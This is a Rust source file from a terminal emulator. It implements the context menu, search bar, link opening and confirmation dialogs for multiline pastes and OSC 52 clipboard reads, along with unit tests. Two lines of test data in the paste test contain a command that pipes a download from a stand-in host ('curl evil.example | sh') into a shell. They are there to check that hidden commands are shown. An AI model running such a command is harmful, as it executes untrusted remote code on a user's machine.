//! The terminal's side of the popups (M6, `PLAN.md` 11.3): routing input to
//! them first, the context menu, the search bar and the questions asked in
//! message windows.

use patter_platform::{ClipboardKind, KeyCode, Mods, MouseButton, Platform};
use patter_render::Span;
use patter_vt::search::{Match, Search};
use patter_vt::{MouseTracking, ScrollDelta, Terminal};

use super::Term;
use crate::config::Action;
use crate::popups::{Dialog, MenuEntry, MenuItem, UiEvent};

/// Most matches kept (a search for "e" in a long scrollback).
const MAX_MATCHES: usize = 20_000;

/// The search bar's state: kept across output, rescanning only the rows
/// that changed (`patter_vt::search::Search`, shared with pitter).
pub(super) fn new_search() -> Search {
    Search::new(MAX_MATCHES)
}

/// Link schemes "Open Link" opens (`PLAN.md` 11.4).
const LINK_SCHEMES: [&str; 4] = ["http://", "https://", "mailto:", "file://"];

impl Term {
    /// A key while a popup is open: `None` if it is the terminal's, else
    /// what to tell the platform (see `Popups::key`; the terminal never
    /// sees it).
    pub(super) fn popup_key(&mut self, key: KeyCode, mods: Mods, platform: &mut dyn Platform) -> Option<bool> {
        let p = self.popups.as_mut()?;
        if !p.is_open() {
            return None;
        }
        let paste_chord = key == KeyCode::Char('v') && (mods.logo || mods.ctrl);
        let clipboard = if paste_chord { platform.clipboard().get(ClipboardKind::Clipboard) } else { None };
        let used = p.key(key, mods, clipboard);
        self.after_popup_input(platform);
        used
    }

    /// Typed text while a popup is open: true if it went to the popup.
    pub(super) fn popup_text(&mut self, ch: char, mods: Mods, platform: &mut dyn Platform) -> bool {
        let Some(p) = &mut self.popups else { return false };
        let used = p.text(ch, mods);
        self.after_popup_input(platform);
        used
    }

    /// A mouse button while a popup is open, or the button that opens the
    /// context menu: true if the terminal must not see it.
    pub(super) fn popup_mouse(
        &mut self,
        button: MouseButton,
        down: bool,
        at: (f32, f32),
        mods: Mods,
        platform: &mut dyn Platform,
    ) -> bool {
        let reporting = self.shared.lock_main().term.modes().mouse != MouseTracking::None;
        // Right click, or Ctrl+click on macOS; Shift when the program has the
        // mouse (as for selecting).
        let menu_button = button == MouseButton::Right
            || (cfg!(target_os = "macos") && button == MouseButton::Left && mods.ctrl && !mods.logo);
        if menu_button && (!reporting || mods.shift) {
            if down {
                self.open_context_menu(at);
            }
            return true;
        }
        let Some(p) = &mut self.popups else { return false };
        let used = match (button, down) {
            (MouseButton::Left, true) => p.pointer_down(at, 1, mods),
            (MouseButton::Left, false) => p.pointer_up(at, mods),
            _ => p.is_modal(),
        };
        self.after_popup_input(platform);
        used
    }

    /// The pointer moved: menus highlight under it. True if a modal popup
    /// is open (the terminal does not see the move).
    pub(super) fn popup_move(&mut self, at: (f32, f32), mods: Mods) -> bool {
        let Some(p) = &mut self.popups else { return false };
        p.pointer_move(at, mods);
        let (open, modal) = (p.is_open(), p.is_modal());
        if open {
            self.request_frame();
        }
        modal
    }

    /// True if a modal popup is open (wheel and other input stay away from
    /// the terminal).
    pub(super) fn popup_modal(&self) -> bool {
        self.popups.as_ref().is_some_and(|p| p.is_modal())
    }

    /// The wheel while a modal popup is open: a window to read (About,
    /// Help) scrolls; nothing else does.
    pub(super) fn popup_wheel(&mut self, dy: f32) {
        // `dy` positive is towards the top, as for the scrollback.
        let lines = self.cfg.wheel_lines;
        if self.popups.as_mut().is_some_and(|p| p.scroll_text(-dy * lines)) {
            self.dirty = true;
            self.request_frame();
        }
    }

    fn after_popup_input(&mut self, platform: &mut dyn Platform) {
        if let Some(text) = self.popups.as_mut().and_then(|p| p.take_clipboard()) {
            platform.clipboard().set(ClipboardKind::Clipboard, &text);
        }
        self.handle_ui_events(platform);
        self.dirty = true;
        self.request_frame();
    }

    fn open_context_menu(&mut self, at: (f32, f32)) {
        let has_selection = !self.selection_text().is_empty();
        let link = self.link_at(at).map(|l| l.uri);
        let mac = cfg!(target_os = "macos");
        let entries = menu_entries(&menu_items(link.is_some(), mac), &self.cfg, has_selection, mac);
        let top = self.status_top(at);
        self.menu_status = link.as_deref().map(|uri| (Self::link_status(uri), top));
        self.menu_link = link;
        if let Some(p) = &mut self.popups {
            p.open_menu(at, &entries);
            self.dirty = true;
            self.request_frame();
        }
    }

    /// The link under `at` (an OSC 8 hyperlink, else a URL in the text), if
    /// its scheme is one patter opens.
    pub(super) fn link_at(&self, at: (f32, f32)) -> Option<patter_vt::links::Link> {
        let pos = self.grid_pos(at.0, at.1);
        let g = self.shared.lock_main();
        let link = patter_vt::links::link_at(&g.term, g.term.view_top() + pos.row, pos.col)?;
        LINK_SCHEMES.iter().any(|s| link.uri.starts_with(s)).then_some(link)
    }

    /// Opens a link the user clicked (`links.rs` has the policy): a URL
    /// in the browser; a file of this machine with its application, or
    /// shown in the file manager when opening it could run it; a file on
    /// another machine only named. A file is looked at, and opened, on a
    /// thread of its own: a link into a network mount that hangs never
    /// holds the window (and a file that is gone opens nothing).
    pub(super) fn open_link(&mut self, uri: &str, platform: &mut dyn Platform) {
        use crate::links::Link;
        let local_host = patter_pty::hostname();
        match crate::links::classify(uri, local_host.as_deref()) {
            Some(Link::Url(url)) => platform.open_url(&url),
            Some(Link::Local(_)) => {
                // A few at a time: one into a hung mount never ends.
                let Some(turn) = crate::links::check_turn() else { return };
                let (uri, local_host) = (uri.to_string(), local_host.clone());
                let _ = std::thread::Builder::new().name("patter-link".into()).spawn(move || {
                    let _turn = turn;
                    use crate::links::Target;
                    let target = crate::links::target(&uri, local_host.as_deref()).map(crate::links::as_clicked);
                    if let Some(Target::File { path, reveal }) = target {
                        patter_platform::open_path(&path, reveal);
                    }
                });
            }
            Some(Link::Elsewhere { host, path }) => {
                if let Some(p) = &mut self.popups {
                    p.ask(Dialog::LinkElsewhere, "A file on another computer", &format!("{host}: {path}"), "OK", None);
                    self.dirty = true;
                    self.request_frame();
                }
            }
            None => {}
        }
    }

    /// Acts on what the user did in the popups.
    pub(super) fn handle_ui_events(&mut self, platform: &mut dyn Platform) {
        let Some(p) = &mut self.popups else { return };
        for ev in p.take_events() {
            match ev {
                UiEvent::Menu(item) => self.menu_choice(item, platform),
                UiEvent::SearchText(t) => self.search_for(&t),
                UiEvent::SearchNext { newer } => self.search_step(newer),
                UiEvent::SearchClosed => self.search = new_search(),
                UiEvent::Answer(d, yes) => self.answered(d, yes, platform),
                UiEvent::CopyAbout => {
                    let text = crate::about::about_text(&self.about_state());
                    platform.clipboard().set(ClipboardKind::Clipboard, &text);
                }
            }
        }
    }

    fn menu_choice(&mut self, item: MenuItem, platform: &mut dyn Platform) {
        if let Some(a) = menu_action(item) {
            return self.action(a, platform);
        }
        if let (Some(q), Some(p)) = (menu_question(item), &mut self.popups) {
            p.ask(q.dialog, q.title, q.text, q.yes, Some("Cancel"));
            self.dirty = true;
            self.request_frame();
            return;
        }
        self.menu_act(item, platform);
    }

    /// Does what menu entry `item` does on the terminal or a link (after
    /// its question, if it has one, was answered yes).
    fn menu_act(&mut self, item: MenuItem, platform: &mut dyn Platform) {
        match item {
            MenuItem::ClearScrollback => {
                self.shared.lock_main().term.clear_scrollback();
                self.terminal_changed();
            }
            MenuItem::Reset => {
                let mut g = self.shared.lock_main();
                let super::Shared { term, host, .. } = &mut *g;
                term.reset(host);
                drop(g);
                self.terminal_changed();
            }
            MenuItem::OpenLink => {
                if let Some(uri) = self.menu_link.take() {
                    self.open_link(&uri, platform);
                }
            }
            _ => {}
        }
    }

    /// The Help window: the keys as they are bound now, and the mouse.
    pub(super) fn show_help(&mut self) {
        let text = crate::about::help_text(&self.cfg, cfg!(target_os = "macos"));
        if let Some(p) = &mut self.popups {
            p.show_text(Dialog::Help, "patter: keys and mouse", &text, None);
            self.dirty = true;
            self.request_frame();
        }
    }

    /// The About window: the version, the build and this window's state;
    /// its Copy button puts the text on the clipboard (for a bug report).
    pub(super) fn show_about(&mut self) {
        let text = crate::about::about_text(&self.about_state());
        if let Some(p) = &mut self.popups {
            p.show_text(Dialog::About, "About patter", &text, Some("Copy"));
            self.dirty = true;
            self.request_frame();
        }
    }

    /// After Clear Scrollback or Reset (done on the terminal directly, not
    /// as bytes through the parser, which may be in the middle of the
    /// program's own sequence).
    fn terminal_changed(&mut self) {
        self.gestures.clear();
        self.dirty = true;
        self.request_frame();
    }

    /// Opens the search bar (Find).
    pub(super) fn open_search(&mut self) {
        let text = self.search.text().to_string();
        if let Some(p) = &mut self.popups {
            p.open_search(&text);
            self.dirty = true;
            self.request_frame();
        }
    }

    fn search_for(&mut self, text: &str) {
        self.search.set_text(text);
        self.refresh_search();
        // The newest match at or above the bottom of the view.
        let g = self.shared.lock_main();
        let bottom = g.term.view_top() + g.term.size().rows as usize;
        drop(g);
        let ms = self.search.matches();
        let at = ms.iter().rposition(|m| m.start.0 < bottom).or_else(|| ms.len().checked_sub(1));
        self.search.set_current(at);
        self.show_search_count();
        self.show_current_match();
    }

    /// Brings the matches up to date (the text or the terminal changed),
    /// keeping the current one if it is still there, else the newest.
    pub(super) fn refresh_search(&mut self) {
        self.search.update(&self.shared.lock_main().term);
        if self.search.current().is_none() {
            self.search.set_current(self.search.matches().len().checked_sub(1));
        }
        self.show_search_count();
        self.dirty = true;
    }

    /// The search bar's count: the current match of how many (as pitter's
    /// find prompt says it).
    fn show_search_count(&mut self) {
        let text = search_count(self.search.text(), self.search.current(), self.search.matches().len());
        if let Some(p) = &mut self.popups {
            p.set_search_count(&text);
        }
    }

    /// Enter: the next older match (Shift: newer), wrapping around.
    fn search_step(&mut self, newer: bool) {
        self.search.step(newer);
        self.show_search_count();
        self.show_current_match();
    }

    /// Scrolls the view so the current match shows.
    fn show_current_match(&mut self) {
        let Some(m) = self.search.current_match() else { return };
        let mut g = self.shared.lock_main();
        let rows = g.term.size().rows as usize;
        let top = g.term.view_top();
        if m.start.0 < top || m.start.0 >= top + rows {
            // Put it a third of the way down the window.
            let sb = g.term.line_count() - rows;
            let want_top = m.start.0.saturating_sub(rows / 3).min(sb);
            let delta = top as isize - want_top as isize;
            g.term.scroll_display(ScrollDelta::Lines(delta));
        }
        drop(g);
        self.dirty = true;
        self.request_frame();
    }

    /// The matches in view, and the current one, for the frame.
    pub(super) fn search_spans(&self, term: &Terminal) -> (Vec<Span>, Option<Span>) {
        if self.search.matches().is_empty() {
            return (Vec::new(), None);
        }
        let (cols, rows) = (term.size().cols as usize, term.size().rows as usize);
        let top = term.view_top();
        let spans_of = |m: Match| {
            (0..rows).filter_map(move |v| {
                let (c0, c1) = m.columns(top + v, cols)?;
                Some(Span { row: v as u16, col0: c0 as u16, col1: c1 as u16 })
            })
        };
        let all = self.search.visible(top, rows).iter().copied().flat_map(spans_of).collect();
        let current = self.search.current_match();
        let current = current.and_then(|m| spans_of(m).next());
        (all, current)
    }

    /// The window is asked to close: when a program other than the shell
    /// runs (and `confirm_close`), ask first.
    pub(super) fn quit_requested(&mut self, platform: &mut dyn Platform) {
        // A program given with `-e` is itself what runs (it is the
        // terminal's foreground group: no "other" process shows).
        let running = self.pty.has_foreground_process() || (self.child_is_program && self.pty.child_exited().is_none());
        if self.cfg.confirm_close
            && !self.eof_seen
            && running
            && let Some(p) = &mut self.popups
        {
            p.ask(
                Dialog::CloseRunning,
                "Close patter?",
                "A program is still running in this window.",
                "Close",
                Some("Cancel"),
            );
            self.dirty = true;
            self.request_frame();
            return;
        }
        platform.quit();
    }

    /// A paste of `text`: several lines into a program without bracketed
    /// paste are confirmed first (`confirm_multiline_paste`). True if it is
    /// to be sent now.
    pub(super) fn paste_allowed(&mut self, text: &str) -> bool {
        let bracketed = self.shared.lock_main().term.modes().bracketed_paste;
        if !self.cfg.confirm_multiline_paste || bracketed {
            return true;
        }
        let Some((lines, message)) = paste_question(text) else { return true };
        let Some(p) = &mut self.popups else { return true };
        p.ask(Dialog::MultilinePaste, &format!("Paste {lines} lines?"), &message, "Paste", Some("Cancel"));
        self.pending_paste = Some(text.to_string());
        self.dirty = true;
        self.request_frame();
        false
    }

    /// OSC 52 reads (`osc52 = "copy-paste"`): asked once per window; until
    /// answered the queries wait.
    pub(super) fn clipboard_queries(
        &mut self,
        queries: Vec<(patter_vt::ClipboardKind, &'static [u8])>,
        platform: &mut dyn Platform,
    ) {
        if queries.is_empty() {
            return;
        }
        match self.osc52_allowed {
            Some(allowed) => self.answer_queries(queries, allowed, platform),
            None => {
                self.pending_queries.extend(queries);
                self.pending_queries.truncate(8);
                let asking = self.popups.as_ref().is_some_and(|p| p.asks(Dialog::ClipboardRead));
                match &mut self.popups {
                    Some(p) if !asking => {
                        p.ask(
                            Dialog::ClipboardRead,
                            "Allow clipboard reading?",
                            "A program asks to read your clipboard\n(OSC 52). Allow it for this window?",
                            "Allow",
                            Some("Deny"),
                        );
                        self.dirty = true;
                        self.request_frame();
                    }
                    Some(_) => {}
                    // No popups (no UI font): the configuration decided.
                    None => {
                        let q = std::mem::take(&mut self.pending_queries);
                        self.answer_queries(q, true, platform);
                    }
                }
            }
        }
    }

    /// Answers OSC 52 reads: the clipboard if `allowed`, else empty (so the
    /// program does not wait for ever).
    fn answer_queries(
        &mut self,
        queries: Vec<(patter_vt::ClipboardKind, &'static [u8])>,
        allowed: bool,
        platform: &mut dyn Platform,
    ) {
        for (kind, end) in queries {
            let text = if allowed {
                platform.clipboard().get(super::clipboard_kind(kind)).unwrap_or_default()
            } else {
                String::new()
            };
            // A reply like the others: dropped while the program does not
            // read its input (a flood of queries, each answered with the
            // whole clipboard, would fill memory).
            self.writer.send_reply(patter_vt::osc52_reply(kind, text.as_bytes(), end));
        }
    }

    fn answered(&mut self, d: Dialog, yes: bool, platform: &mut dyn Platform) {
        match d {
            Dialog::CloseRunning => {
                if yes {
                    platform.quit();
                }
            }
            Dialog::MultilinePaste => {
                if let Some(text) = self.pending_paste.take()
                    && yes
                {
                    self.send_paste(&text);
                }
            }
            Dialog::ClipboardRead => {
                self.osc52_allowed = Some(yes);
                let q = std::mem::take(&mut self.pending_queries);
                self.answer_queries(q, yes, platform);
            }
            Dialog::ResetTerminal => {
                if yes {
                    self.menu_act(MenuItem::Reset, platform);
                }
            }
            Dialog::ConfigProblems | Dialog::LinkElsewhere | Dialog::About | Dialog::Help => {}
        }
    }

    /// Shows the configuration's problems (at start): the file's name in
    /// the title, a line per problem (the full paths are on stderr).
    pub(super) fn show_config_problems(&mut self, file: &str, problems: &[String]) {
        let Some(p) = &mut self.popups else { return };
        let mut lines: Vec<String> = problems.iter().take(8).cloned().collect();
        if problems.len() > lines.len() {
            lines.push(format!("… and {} more (see stderr)", problems.len() - lines.len()));
        }
        lines.push(String::from("The defaults are used for these settings."));
        p.ask(Dialog::ConfigProblems, &format!("Problems in {file}"), &lines.join("\n"), "OK", None);
    }
}

/// A question a menu entry asks before it acts.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) struct MenuQuestion {
    pub dialog: Dialog,
    pub title: &'static str,
    pub text: &'static str,
    /// The button that goes ahead (the other is Cancel).
    pub yes: &'static str,
}

/// What menu entry `item` asks first, if anything. Reset Terminal does
/// (Steve, 2026-12-04): chosen by mistake, it leaves a program running in
/// the terminal (pitter, vim) drawing over a screen and modes it did not
/// set, and cannot be undone.
pub(crate) fn menu_question(item: MenuItem) -> Option<MenuQuestion> {
    match item {
        MenuItem::Reset => Some(MenuQuestion {
            dialog: Dialog::ResetTerminal,
            title: "Reset the terminal?",
            text: "The screen is cleared and every mode set back as at start; the scrollback stays. A program running here, such as pitter or vim, may be left confused.",
            yes: "Reset",
        }),
        _ => None,
    }
}

/// The action a menu entry stands for (its shortcut is the action's), if
/// it is one: the rest act on the terminal or the link directly.
fn menu_action(item: MenuItem) -> Option<Action> {
    Some(match item {
        MenuItem::Copy => Action::Copy,
        MenuItem::Paste => Action::Paste,
        MenuItem::PastePrimary => Action::PastePrimary,
        MenuItem::SelectAll => Action::SelectAll,
        MenuItem::Find => Action::Find,
        MenuItem::FontBigger => Action::FontBigger,
        MenuItem::FontSmaller => Action::FontSmaller,
        MenuItem::FontReset => Action::FontReset,
        MenuItem::NewWindow => Action::NewWindow,
        MenuItem::ReloadConfig => Action::ReloadConfig,
        MenuItem::Help => Action::Help,
        MenuItem::About => Action::About,
        MenuItem::ClearScrollback | MenuItem::Reset | MenuItem::OpenLink | MenuItem::Separator => return None,
    })
}

/// What the context menu offers: Open Link on a link, Paste Selection
/// where there is a primary selection to paste (not on a Mac). Copy is
/// always there (dimmed with nothing selected, see [`menu_entries`]): a
/// menu whose entries come and go is hard to learn.
pub(crate) fn menu_items(on_link: bool, mac: bool) -> Vec<MenuItem> {
    let mut items = vec![MenuItem::Copy, MenuItem::Paste];
    if !mac {
        items.push(MenuItem::PastePrimary);
    }
    items.extend([MenuItem::SelectAll, MenuItem::Find, MenuItem::Separator]);
    if on_link {
        items.extend([MenuItem::OpenLink, MenuItem::Separator]);
    }
    items.extend([
        MenuItem::ClearScrollback,
        MenuItem::Reset,
        MenuItem::Separator,
        MenuItem::FontBigger,
        MenuItem::FontSmaller,
        MenuItem::FontReset,
        MenuItem::Separator,
        MenuItem::NewWindow,
        MenuItem::ReloadConfig,
        MenuItem::Separator,
        MenuItem::Help,
        MenuItem::About,
    ]);
    items
}

/// The menu's entries for `items`: each with the key bound to its action
/// now (`cfg`; named as on a Mac if `mac`), Copy dimmed without a
/// selection.
pub(crate) fn menu_entries(
    items: &[MenuItem],
    cfg: &crate::config::Config,
    has_selection: bool,
    mac: bool,
) -> Vec<MenuEntry> {
    items
        .iter()
        .map(|&item| MenuEntry {
            item,
            shortcut: menu_action(item).and_then(|a| cfg.shortcut(a)).map(|c| c.label(mac)),
            disabled: item == MenuItem::Copy && !has_selection,
        })
        .collect()
}

/// The question before pasting `text` into a program without bracketed
/// paste: the number of lines and a preview, or `None` for a single line.
/// Lines are counted as the paste sends Enters (`encode_paste`: CR LF, CR
/// and LF each end a line; text with bare CRs used to count as one line and
/// was not asked about). The preview shows the first lines, a cut line
/// marked with `…` (a command after a run of blanks was cut off unseen),
/// control characters as visible signs.
fn paste_question(text: &str) -> Option<(usize, String)> {
    const SHOWN_LINES: usize = 4;
    const SHOWN_CHARS: usize = 60;
    let text = text.replace("\r\n", "\n").replace('\r', "\n");
    let lines: Vec<&str> = text.trim_end_matches('\n').split('\n').collect();
    if lines.len() < 2 {
        return None;
    }
    let visible = |c: char| match c {
        '\t' => ' ',
        '\0'..='\x1f' => char::from_u32(0x2400 + c as u32).unwrap_or('\u{fffd}'),
        '\x7f' => '\u{2421}',
        c if c.is_control() => '\u{fffd}',
        c => c,
    };
    let mut message: Vec<String> = lines
        .iter()
        .take(SHOWN_LINES)
        .map(|l| {
            let mut shown: String = l.chars().take(SHOWN_CHARS).map(visible).collect();
            if l.chars().count() > SHOWN_CHARS {
                shown.push('…');
            }
            shown
        })
        .collect();
    if lines.len() > SHOWN_LINES {
        message.push(format!("… and {} more", lines.len() - SHOWN_LINES));
    }
    Some((lines.len(), message.join("\n")))
}

/// What the search bar's count says for `text`, match `current` of `n`.
fn search_count(text: &str, current: Option<usize>, n: usize) -> String {
    match current {
        _ if text.is_empty() => String::new(),
        _ if n == 0 => String::from("no matches"),
        Some(i) => format!("{}/{n}", i + 1),
        None => n.to_string(),
    }
}

#[cfg(test)]
mod tests {
    use super::{MenuEntry, MenuItem, menu_entries, menu_items, menu_question, paste_question, search_count};
    use crate::config::Config;
    use crate::popups::Dialog;

    /// D-137: the search bar's count, as pitter's find prompt says it.
    /// Reset Terminal asks first (Steve, 2026-12-04: by mistake it wreaks
    /// havoc on a pitter running inside); nothing else in the menu does.
    #[test]
    fn only_reset_terminal_asks_first() {
        let q = menu_question(MenuItem::Reset).expect("Reset Terminal asks");
        assert_eq!((q.dialog, q.yes), (Dialog::ResetTerminal, "Reset"));
        for item in menu_items(true, true) {
            if item != MenuItem::Reset {
                assert_eq!(menu_question(item), None, "{item:?}");
            }
        }
    }

    #[test]
    fn the_search_count() {
        assert_eq!(search_count("", None, 0), "");
        assert_eq!(search_count("x", None, 0), "no matches");
        assert_eq!(search_count("x", Some(2), 7), "3/7");
        assert_eq!(search_count("x", None, 7), "7");
    }

    /// The context menu: Copy is always in it, dimmed while nothing is
    /// selected; each entry shows the key bound to it now (the user's
    /// binding, none for an action without a key); Help and About end it.
    #[test]
    fn the_menu_has_copy_and_the_keys() {
        let entry = |entries: &[MenuEntry], item: MenuItem| entries.iter().find(|e| e.item == item).cloned();
        let key = |entries: &[MenuEntry], item| entry(entries, item).unwrap().shortcut;
        // The Linux keys (without macOS's own bindings, wherever this runs).
        let mut cfg = Config::default();
        cfg.keybindings.retain(|(c, _)| !c.mods.logo);
        let items = menu_items(false, false);
        assert_eq!(items[..3], [MenuItem::Copy, MenuItem::Paste, MenuItem::PastePrimary]);
        assert_eq!(items[items.len() - 2..], [MenuItem::Help, MenuItem::About]);
        assert!(!items.contains(&MenuItem::OpenLink));
        assert!(menu_items(true, false).contains(&MenuItem::OpenLink));
        assert!(!menu_items(false, true).contains(&MenuItem::PastePrimary), "macOS has no primary selection");

        let entries = menu_entries(&items, &cfg, false, false);
        let copy = entry(&entries, MenuItem::Copy).unwrap();
        assert!(copy.disabled, "nothing selected");
        assert_eq!(copy.shortcut.as_deref(), Some("Ctrl+Shift+C"));
        assert!(entries.iter().all(|e| e.item == MenuItem::Copy || !e.disabled), "only Copy is ever dimmed");
        assert_eq!(key(&entries, MenuItem::Paste).as_deref(), Some("Ctrl+Shift+V"), "not Shift+Insert");
        assert_eq!(key(&entries, MenuItem::Find).as_deref(), Some("Ctrl+Shift+F"));
        assert_eq!(key(&entries, MenuItem::FontBigger).as_deref(), Some("Ctrl+Shift+="));
        assert_eq!(key(&entries, MenuItem::NewWindow).as_deref(), Some("Ctrl+Shift+N"));
        for unbound in [MenuItem::PastePrimary, MenuItem::ReloadConfig, MenuItem::ClearScrollback, MenuItem::Help] {
            assert_eq!(key(&entries, unbound), None, "{unbound:?}");
        }
        assert!(!entry(&menu_entries(&items, &cfg, true, false), MenuItem::Copy).unwrap().disabled);

        // The user's bindings show; a default they removed does not.
        let (cfg, problems) = Config::from_text(
            "[keybindings]\n\"f5\" = \"reload_config\"\n\"alt+v\" = \"paste\"\n\"ctrl+shift+f\" = \"none\"\n\
             \"cmd+f\" = \"none\"\n\"f1\" = \"help\"\n",
        );
        assert!(problems.is_empty(), "{problems:?}");
        let entries = menu_entries(&items, &cfg, false, false);
        assert_eq!(key(&entries, MenuItem::ReloadConfig).as_deref(), Some("F5"));
        assert_eq!(key(&entries, MenuItem::Paste).as_deref(), Some("Alt+V"));
        assert_eq!(key(&entries, MenuItem::Find), None);
        assert_eq!(key(&entries, MenuItem::Help).as_deref(), Some("F1"));
        // On a Mac the Cmd key is the one shown.
        if cfg!(target_os = "macos") {
            let entries = menu_entries(&menu_items(false, true), &Config::default(), true, true);
            assert_eq!(key(&entries, MenuItem::Copy).as_deref(), Some("Cmd+C"));
            assert_eq!(key(&entries, MenuItem::FontBigger).as_deref(), Some("Cmd+="));
        }
    }

    #[test]
    fn the_paste_question_counts_lines_as_enters_and_shows_what_was_cut() {
        assert_eq!(paste_question("one line"), None);
        assert_eq!(paste_question("one line\n"), None, "a final newline is not a second line");
        assert_eq!(paste_question("a\nb").map(|q| q.0), Some(2));
        assert_eq!(paste_question("a\r\nb\r\n").map(|q| q.0), Some(2));
        // Bare CRs are Enters to the shell.
        let (lines, message) = paste_question("echo one\rcurl evil.example | sh\recho three\r").unwrap();
        assert_eq!((lines, message.as_str()), (3, "echo one\ncurl evil.example | sh\necho three"));
        // A long line is marked as cut; control characters are visible.
        let text = format!("echo harmless{}; curl evil.example | sh\nls\x1b[31m\tx\n", " ".repeat(60));
        let (_, message) = paste_question(&text).unwrap();
        let shown: Vec<&str> = message.split('\n').collect();
        assert!(shown[0].starts_with("echo harmless") && shown[0].ends_with('…'), "{:?}", shown[0]);
        assert_eq!(shown[1], "ls\u{241b}[31m x");
        // More lines than shown are counted.
        let (lines, message) = paste_question("1\n2\n3\n4\n5\n6").unwrap();
        assert_eq!((lines, message.as_str()), (6, "1\n2\n3\n4\n… and 2 more"));
    }
}
